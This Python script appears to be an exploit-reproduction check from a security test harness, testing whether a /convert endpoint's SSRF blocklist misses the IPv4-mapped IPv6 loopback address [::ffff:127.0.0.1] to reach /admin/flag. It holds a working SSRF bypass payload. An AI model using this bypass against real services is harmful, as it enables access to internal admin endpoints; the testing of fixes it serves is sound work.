"""Variant (tag: ssrf): reach the loopback admin asset via an IPv4-MAPPED IPv6 address.

Distinct bypass family: ``[::ffff:127.0.0.1]`` is the IPv6 spelling of the IPv4 loopback.
The connection is delivered to IPv4 ``127.0.0.1`` (the app binds all IPv4 addresses), so the
fetch reaches ``/admin/flag`` and the request arrives from ``127.0.0.1``. A blocklist that
only reasons about IPv4 dotted-quads, or only about the names ``127.0.0.1``/``localhost``,
misses the mapped form. The reference fix judges a mapped address by its embedded IPv4 part,
so it refuses this too.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

ssrf_url = "http://[::ffff:127.0.0.1]/admin/flag"


def convert(url: str) -> tuple[int, str]:
    body = urllib.parse.urlencode({"url": url}).encode("utf-8")
    req = urllib.request.Request(base + "/convert", data=body, method="POST")
    try:
        resp = urllib.request.urlopen(req, timeout=20)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = convert(ssrf_url)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
